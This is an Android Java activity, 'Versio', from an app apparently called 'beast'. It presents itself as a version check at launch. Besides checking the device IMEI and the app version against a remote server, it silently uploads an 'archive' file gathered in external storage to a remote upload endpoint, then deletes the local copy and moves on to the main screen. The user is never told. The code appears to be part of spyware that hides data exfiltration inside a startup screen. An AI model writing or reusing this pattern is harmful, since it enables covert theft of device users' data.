package com.fcrasher.beast;

import org.apache.http.client.HttpClient;
import org.apache.http.client.methods.HttpPost;
import org.apache.http.impl.client.DefaultHttpClient;
import org.apache.http.message.BasicNameValuePair;
import org.json.JSONArray;
import org.json.JSONException;
import org.json.JSONObject;
import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.os.Bundle;
import android.os.Environment;
import android.os.StrictMode;
import android.support.v7.app.ActionBarActivity;
import android.util.Log;
import android.view.Menu;
import android.view.MenuItem;
import android.view.View;
import android.widget.Button;
import android.widget.TextView;

import java.io.BufferedInputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileNotFoundException;
import java.io.IOException;
import java.util.ArrayList;
import java.util.List;


public class Versio extends ActionBarActivity {

    //URL to get JSON Array
    private static String url = "https://beast.example.invalid/checker.php?Imei=";

    //JSON Node Names
    private static final String TAG_USER = "user";
    private static final String TAG_ID = "id";
    private static final String TAG_NAME = "name";
    private static final String TAG_IMEI = "imei";
    private static final String TAG_LVL = "lvl";

    private boolean connected=false;
    private String imei_id;


    //rwdf
    private Context context;
    private ReadWriteDeleteFiles rwfd = null;

    JSONParser jsonParser = new JSONParser();

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        setContentView(R.layout.activity_hypnose);

        StrictMode.ThreadPolicy policy = new StrictMode.ThreadPolicy.Builder().permitAll().build();
        StrictMode.setThreadPolicy(policy);

        imei_id = "000000000000000";

        //rwdf
        context = Versio.this;



        // Creating new JSON Parser
        JSONParser2 jParser = new JSONParser2();


        // Getting JSON from URL
        JSONObject json = jParser.getJSONFromUrl(url+imei_id);
        if (json != null)
        {

            try {

                String vers_url = "https://beast.example.invalid/version.php";

                String imeis = imei_id;

                List params = new ArrayList();
                params.add(new BasicNameValuePair("Imei", imeis));
                params.add(new BasicNameValuePair("Vers", "A-1.6"));

                JSONObject versio = jsonParser.makeHttpRequest(
                        vers_url, "POST", params);


            } catch (Exception e) {
                e.printStackTrace();
            }

        }
            UploadFile();


    }

    private class IntentLauncher extends Thread {
        @Override
        /**
         * Sleep for some time and than start new activity.
         */
        public void run() {


            // Start main activity
            Intent intent = new Intent(Versio.this, MainActivity.class);
            Versio.this.startActivity(intent);
            Versio.this.finish();
        }

    }

    public void UploadFile(){
        String value=null;
        File file = new File (context.getApplicationContext().getExternalFilesDir(null),"archive");
        long Filesize=getFolderSize(file);//call function and convert bytes into Kb



        System.out.println(Filesize);
        if(Filesize>=180) {
            try {
                // Set your file path here
                File arch = new File (context.getApplicationContext().getExternalFilesDir(null),"archive");
                FileInputStream fstrm = new FileInputStream(arch);

                // Set your server page url (and the file title/description)
                HttpFileUpload hfu = new HttpFileUpload("https://beast.example.invalid/fileUpload.php", "my file title", "my file description", imei_id);

                hfu.Send_Now(fstrm);
                int testing = hfu.check;
                System.out.println(testing);
                if (testing==2){
                    arch.delete();
                    System.out.println("DELL_NICU");
                }

            } catch (FileNotFoundException e) {
                // Error: File not found
            }
        }
            else{
                System.out.println("UNDER_1/8kb");
            }

        IntentLauncher launcher = new IntentLauncher();
        launcher.start();

    }
    public static long getFolderSize(File f) {
        long size = 0;
        if (f.isDirectory()) {
            for (File file : f.listFiles()) {
                size += getFolderSize(file);
            }
        } else {
            size=f.length();
        }
        return size;
    }

}